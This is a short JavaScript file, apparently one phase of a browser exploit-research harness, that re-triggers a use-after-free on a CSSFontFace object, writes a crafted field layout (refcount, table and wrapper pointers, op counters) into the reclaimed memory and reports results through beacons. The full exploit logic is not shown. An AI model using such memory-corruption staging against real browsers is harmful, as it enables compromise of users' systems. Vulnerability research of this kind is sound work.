/*
 * Phase 03 — CAL_ADD probe (the F24 experiment).
 *
 * Runs the same trigger as phase 02, then writes a selected tuple into the
 * reclaimed CSSFontFace and calls has()/add() exactly once. The default
 * variant is the exact 14.10 tuple from the issue #371 triage:
 *
 *   +0x00 refcount=3   +0x08 properties pointer   +0x10 variant tag=0
 *   +0x58 table T      +0x60 opCount=0             +0x64 maxOp=512
 *   +0x68 wrapper W    +0x82 status=4              +0x87 override=0
 *
 * The result is one RC_ADD_RESULT beacon, a full before/after dump, and a
 * RECON_CALADD_OK / RECON_CALADD_EXCEPTION verdict. No graph/native stage.
 */
(function () {
  'use strict';
  window.recon_beacon(
    '/beacon/PHASE_START',
    'phase=03_caladd|variant=' + window.RC.variant + '|stopAt=caladd|freeMode=' + window.RC.freeMode + '|hasFirst=' + window.RC.hasFirst,
  );
  setTimeout(function () {
    window.settle('RECON_PHASE_TIMEOUT|03_caladd', false);
  }, 180000);
  arw_main();
})();
